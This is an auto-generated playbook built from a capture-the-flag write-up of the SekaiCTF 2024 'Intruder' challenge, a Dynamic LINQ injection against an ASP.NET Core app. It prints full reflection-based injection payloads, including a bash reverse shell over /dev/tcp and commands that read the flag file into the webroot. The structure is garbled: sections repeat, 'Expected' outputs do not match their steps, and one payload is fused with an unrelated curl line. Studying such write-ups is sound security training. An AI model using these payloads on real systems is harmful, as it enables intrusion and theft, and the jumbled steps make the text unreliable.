# Intruder

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D5A8C261DF85DBDB`
> Repository: siunam321/CTF-Writeups
> Original path: SekaiCTF-2024/Web/Intruder/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/SekaiCTF-2024/Web/Intruder/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** SekaiCTF 2024
**Difficulty:** 

## Description

Solved by: @siunam Contributor: @colonneil 89 solves / 100 points Author: @Marc Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆

## Concept

Solved by: @siunam Contributor: @colonneil 89 solves / 100 points Author: @Marc Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Intruder and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Exploitation
- Exploitation (command 2)

## Tools

curl, strings, file, cyberchef, docker

## Phases

### enumeration: Enumeration

Index page: In here, we can see that this web application was built with ASP.NET Core. In the "Books" drop-down menu, we can either view different books or add book: Let's try to add a book: However, when we clicked the "Add" button, nothing happens. In the challenge's description, it says "Due to security issue, you can't add a book now. Please come by later!". Hmm... Maybe we can't add new book. How about view books? In here, we can view the details the book: And search a book's title: Hmm...

```bash
ENTRYPOINT ["dotnet", "CRUD.dll"]
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/SekaiCTF-2024/Web/Intruder)-[2024.08.26|16:01:19(HKT)]
└> file dist.zip 
dist.zip: Zip archive data, at least v2.0 to extract, compression method=deflate
┌[siunam♥Mercury]-(~/ctf/SekaiCTF-2024/Web/Intruder)-[2024.08.26|16:01:20(HKT)]
└> unzip dist.zip 
Archive:  dist.zip
  inflating: Dockerfile              
  inflating: docker-compose.yml      
  inflating: flag.txt                
  inflating: proxy.conf              
   creating: src/
  inflating: src/CRUD                
  inflating: src/CRUD.deps.json      
  inflating: src/CRUD.dll            
  inflating: src/CRUD.pdb            
  inflating: src/CRUD.runtimeconfig.json  
  inflating: src/Microsoft.AspNetCore.Antiforgery.dll  
  inflating: src/Microsoft.AspNetCore.Authentication.Abstractions.dll  
  inflating: src/Microsoft.AspNetCore.Authentication.Cookies.dll  
  [...]
   creating: src/wwwroot/
  inflating: src/wwwroot/CRUD.styles.css  
   creating: src/wwwroot/css/
  inflating: src/wwwroot/css/site.cs
...
using System;
using System.Collections.Generic;
using System.Linq;
using System.Linq.Dynamic.Core;
using CRUD.Controllers;
using CRUD.Models;
using Microsoft.AspNetCore.Mvc;

public class BookCon

**Fallback:** when we clicked the "Add" button, nothing happens.

### enumeration: Enumeration (command 2)

Index page: In here, we can see that this web application was built with ASP.NET Core. In the "Books" drop-down menu, we can either view different books or add book: Let's try to add a book: However, when we clicked the "Add" button, nothing happens. In the challenge's description, it says "Due to security issue, you can't add a book now. Please come by later!". Hmm... Maybe we can't add new book. How about view books? In here, we can view the details the book: And search a book's title: Hmm...

Documented artifact:
") && "".GetType().Assembly.DefinedTypes.Where(it.Name == "AppDomain").First().DeclaredMethods.Where(it.Name == "CreateInstanceAndUnwrap").First().Invoke("".GetType().Assembly.DefinedTypes.Where(it.Name == "AppDomain").First().DeclaredProperties.Where(it.name == "CurrentDomain").First().GetValue(null), "System, Version = {target_ip}, Culture = neutral, PublicKeyToken = b77a5c561934e089; System.Diagnostics.Process".Split(";".ToCharArray())).GetType().Assembly.DefinedTypes.Where(it.Name == "Process").First().DeclaredMethods.Where(it.name == "Start").Take(3).Last().Invoke(null, "/bin/bash;-c \"bash -i >& /dev/tcp/{target_ip}/8001 0>&1\"".Split(";".ToCharArray())).GetType().ToString() == (""}' http://localhost:8000/api/products

**Expected:** ┌[siunam♥Mercury]-(~/ctf/SekaiCTF-2024/Web/Intruder)-[2024.08.26|16:01:19(HKT)]
└> file dist.zip 
dist.zip: Zip archive data, at least v2.0 to extract, compression method=deflate
┌[siunam♥Mercury]-(~/ctf/SekaiCTF-2024/Web/Intruder)-[2024.08.26|16:01:20(HKT)]
└> unzip dist.zip 
Archive:  dist.zip
  inflating: Dockerfile              
  inflating: docker-compose.yml      
  inflating: flag.txt                
  inflating: proxy.conf              
   creating: src/
  inflating: src/CRUD                
  inflating: src/CRUD.deps.json      
  inflating: src/CRUD.dll            
  inflating: src/CRUD.pdb            
  inflating: src/CRUD.runtimeconfig.json  
  inflating: src/Microsoft.AspNetCore.Antiforgery.dll  
  inflating: src/Microsoft.AspNetCore.Authentication.Abstractions.dll  
  inflating: src/Microsoft.AspNetCore.Authentication.Cookies.dll  
  [...]
   creating: src/wwwroot/
  inflating: src/wwwroot/CRUD.styles.css  
   creating: src/wwwroot/css/
  inflating: src/wwwroot/css/site.cs
...
using System;
using System.Collections.Generic;
using System.Linq;
using System.Linq.Dynamic.Core;
using CRUD.Controllers;
using CRUD.Models;
using Microsoft.AspNetCore.Mvc;

public class BookCon

**Fallback:** when we clicked the "Add" button, nothing happens.

### exploitation: Exploitation

Armed with the above information, we can get the flag via: 1. Exfiltrate the flag's filename 2. Read and exfiltrate the flag's file content To do so, we can output the result to the webroot directory, which is at /app/src/wwwroot/. Exfiltrate the flag's filename Read and exfiltrate the flag's file content Flag: <REDACTED_FLAG>

Documented artifact:
") && "".GetType().Assembly.DefinedTypes.Where(it.Name == "AppDomain").First().DeclaredMethods.Where(it.Name == "CreateInstanceAndUnwrap").First().Invoke("".GetType().Assembly.DefinedTypes.Where(it.Name == "AppDomain").First().DeclaredProperties.Where(it.name == "CurrentDomain").First().GetValue(null), "System, Version = {target_ip}, Culture = neutral, PublicKeyToken = b77a5c561934e089; System.Diagnostics.Process".Split(";".ToCharArray())).GetType().Assembly.DefinedTypes.Where(it.Name == "Process").First().DeclaredMethods.Where(it.name == "Start").Take(3).Last().Invoke(null, "/bin/bash;-c \"ls / > /app/src/wwwroot/output.txt\"".Split(";".ToCharArray())).GetType().ToString() == ("

**Expected:** ┌[siunam♥Mercury]-(~/ctf/SekaiCTF-2024/Web/Intruder/src)-[2024.08.26|16:38:39(HKT)]
└> curl https://intruder.chals.sekai.team/output.txt
[...]
flag_08bd7291-c12a-4b99-a470-25851098f290.txt
[...]

### exploitation: Exploitation (command 2)

Armed with the above information, we can get the flag via: 1. Exfiltrate the flag's filename 2. Read and exfiltrate the flag's file content To do so, we can output the result to the webroot directory, which is at /app/src/wwwroot/. Exfiltrate the flag's filename Read and exfiltrate the flag's file content Flag: <REDACTED_FLAG>

Documented artifact:
") && "".GetType().Assembly.DefinedTypes.Where(it.Name == "AppDomain").First().DeclaredMethods.Where(it.Name == "CreateInstanceAndUnwrap").First().Invoke("".GetType().Assembly.DefinedTypes.Where(it.Name == "AppDomain").First().DeclaredProperties.Where(it.name == "CurrentDomain").First().GetValue(null), "System, Version = {target_ip}, Culture = neutral, PublicKeyToken = b77a5c561934e089; System.Diagnostics.Process".Split(";".ToCharArray())).GetType().Assembly.DefinedTypes.Where(it.Name == "Process").First().DeclaredMethods.Where(it.name == "Start").Take(3).Last().Invoke(null, "/bin/bash;-c \"cat /flag_08bd7291-c12a-4b99-a470-25851098f290.txt > /app/src/wwwroot/output.txt\"".Split(";".ToCharArray())).GetType().ToString() == ("

**Expected:** ┌[siunam♥Mercury]-(~/ctf/SekaiCTF-2024/Web/Intruder/src)-[2024.08.26|16:38:39(HKT)]
└> curl https://intruder.chals.sekai.team/output.txt
[...]
flag_08bd7291-c12a-4b99-a470-25851098f290.txt
[...]

### exploitation: Exploitation (command 3)

Armed with the above information, we can get the flag via: 1. Exfiltrate the flag's filename 2. Read and exfiltrate the flag's file content To do so, we can output the result to the webroot directory, which is at /app/src/wwwroot/. Exfiltrate the flag's filename Read and exfiltrate the flag's file content Flag: <REDACTED_FLAG>

```bash
┌[siunam♥Mercury]-(~/ctf/SekaiCTF-2024/Web/Intruder/src)-[2024.08.26|16:38:45(HKT)]
└> curl https://intruder.chals.sekai.team/output.txt
<REDACTED_FLAG>
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/SekaiCTF-2024/Web/Intruder/src)-[2024.08.26|16:38:39(HKT)]
└> curl https://intruder.chals.sekai.team/output.txt
[...]
flag_08bd7291-c12a-4b99-a470-25851098f290.txt
[...]

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `SekaiCTF-2024/Web/Intruder/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/SekaiCTF-2024/Web/Intruder/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
